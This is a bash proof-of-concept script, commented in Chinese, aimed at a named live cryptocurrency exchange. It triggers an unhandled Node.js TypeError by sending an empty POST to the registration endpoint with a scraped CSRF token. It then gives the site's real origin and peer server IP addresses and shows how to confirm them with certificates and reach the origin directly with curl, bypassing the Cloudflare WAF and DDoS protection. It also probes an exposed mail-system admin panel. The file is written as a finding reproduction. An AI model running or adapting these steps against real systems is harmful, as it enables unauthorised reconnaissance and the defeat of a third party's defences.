#!/usr/bin/env bash
# BITBNS 注册接口空体 → 未捕获 Node.js TypeError 回显（REF#8）
# 适用面：Express 系订单/注册 API，错误被框架序列化成 JSON 直出给未认证客户端
# 前置：零账号；端点自身会下发匿名 _csrf；curl 一律 --noproxy '*'（走 mitm 代理会改写响应 = 假阴性）
set -u
T=${1:-https://bitbns.com}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
CJ=$(mktemp)
C=(curl -sS -k --noproxy '*' --max-time 25 -A "$UA" -b "$CJ" -c "$CJ")

echo '== 0) 取匿名 _csrf，同时记录「未登录」基线 REF#100 =='
"${C[@]}" "$T/order/isLoggedIn/" -D hdr0.txt -o body0.txt -w 'isLoggedIn: HTTP %{http_code} %{size_download}B\n'
CSRF=$(awk -F'[=;]' '/^[Ss]et-[Cc]ookie: *_csrf=/{print $2}' hdr0.txt | head -1)
echo "csrf=$CSRF"
cat body0.txt; echo
# 期望: Set-Cookie: _csrf=<32hex>; Path=/
#       [{"status":0,"msg":"Not Logged in.","code":"REF#100"}]

echo '== 1) 主判据：合法 CSRF + 空请求体 → REF#8 未捕获 TypeError =='
"${C[@]}" -X POST "$T/order/register/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "Origin: $T" -H "Referer: $T/trade/" -H "X-CSRF-Token: $CSRF" \
  --data '' -w '\nregister: HTTP %{http_code}\n'
# 命中: HTTP 200
#   [{"status":0,"code":"REF#8","msg":"Oops ! TypeError: Cannot read properties of undefined (reading 'split')"}]
# 判据三要素：① 200 而非 4xx/5xx（异常被 handler 捕获后包装成业务 JSON）
#             ② 文本是 Node.js 原生 TypeError 句式，不是人工文案
#             ③ code 为内部错误码 REF#8（与 REF#5/#100 同一体系）

echo '== 2) 阴性对照：不带 X-CSRF-Token 与 _csrf cookie → 必须退回 REF#5 =='
curl -sS -k --noproxy '*' --max-time 25 -A "$UA" -X POST "$T/order/register/" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data '' -w '\nctrl: HTTP %{http_code}\n'
# 期望: [{"status":0,"msg":"Please reload the page or reopen the app","code":"REF#5"}]
# 这一步是归因的关键：REF#5 = CSRF 闸门拒绝，REF#8 = 已穿过闸门进业务层。
# 若去掉 CSRF 反而拿到 REF#8 → 该注册面根本没有 CSRF 校验（更重的缺陷），本条目结论需重写。

echo '== 3) 正对照（可选，只用自有测试邮箱/占位口令）=='
# 带合法 CSRF + 完整合法字段（email/password 等）→ [{"status":1,"msg":"Successfully registered"}]
# 作用：证明 REF#8 是「字段缺失」分支，而不是端点整体不可用。

rm -f "$CJ"

# ============================================================
# 同轮附带：Cloudflare 源站无回源白名单（WAF/DDoS 可整体跳过）
# 用法: 先 FOFA cert="<domain>" && server!="cloudflare" 取非 CF 段候选
# ============================================================
D='bitbns.com'
ORIGIN='52.220.113.170'      # 本例：AWS ap-southeast-1
PEER='54.255.155.115'        # 本例：同段另一节点，承载 listmonk 邮件系统

echo '== a) 源站确权：CloudFlare Origin CA 证书只可能由该域 CF 账号持有人签发 =='
echo | openssl s_client -connect "$PEER:443" -servername "$D" 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
# 期望: subject=O=CloudFlare, Inc., OU=CloudFlare Origin CA, CN=CloudFlare Origin Certificate
#       SAN=DNS:*.bitbns.com, DNS:bitbns.com
# 注意: Let's Encrypt/DigiCert 不能单独确权（任何 CDN 边缘都有）

echo '== b) 直连源站 vs 过 CF 边缘，逐字节比对 =='
curl -sS -k --noproxy '*' --max-time 20 --resolve access.$D:443:$ORIGIN \
  "https://access.$D/" -D origin_hdr.txt -o origin_access.html -w 'origin: %{http_code} %{size_download}B\n'
curl -sS -k --noproxy '*' --max-time 20 \
  "https://access.$D/" -D cf_hdr.txt -o cf_access.html -w 'cf:     %{http_code} %{size_download}B\n'
md5sum origin_access.html cf_access.html
# 本例: 均为 9c86113a52b31597228bf5ff8b298067（232B，body "<h1>Welcome to new access panel</h1>"）
# 头部分叉: origin_hdr 有 Server: nginx/1.18.0 (Ubuntu) 且无 cf-ray / 无 server: cloudflare
grep -i -E '^(server|cf-ray)' origin_hdr.txt cf_hdr.txt

echo '== c) 面测绘（决定直连收益，别夸大）=='
curl -sS -k --noproxy '*' --max-time 15 -o /dev/null -w 'listmonk /admin/: %{http_code}\n' \
  "https://$PEER/admin/" -H "Host: $PEER"
# 本例 401 + WWW-Authenticate: Basic（listmonk 管理面在位，仅暴露「存在」）

# ============ 判据与常见失败原因 ============
# 判据 1（异常回显）：REF#5 → REF#8 的分叉必须按顺序复现；两者同体不同 code 说明请求确实穿过了 CSRF 层。
# 判据 2（源站无白名单）：直连返回源站原生响应（200/404/301 均可，关键是无 cf-ray），且与过 CF 版本 md5 一致；
#   若直连得到 403 / RST / 超时 → 存在 allowlist，本段不成立。
# 常见失败：
#   - 没带 --noproxy：平台/本机代理改写响应或 TLS 中断 → 全阴性假结论；
#   - 只带 X-CSRF-Token 头但没带 _csrf cookie（或反之）→ 恒 REF#5，误判为「无漏洞」；
#   - csrf 值未按响应重新取（写死旧值 / 换会话）→ REF#5；
#   - 用 GET 复现：该异常只在 POST + 空 body 进入 register handler 时触发；
#   - 把 REF#8 当成可直接读取数据：本轮未取得路径/堆栈/数据，定性只到「运行时与错误码体系泄露」。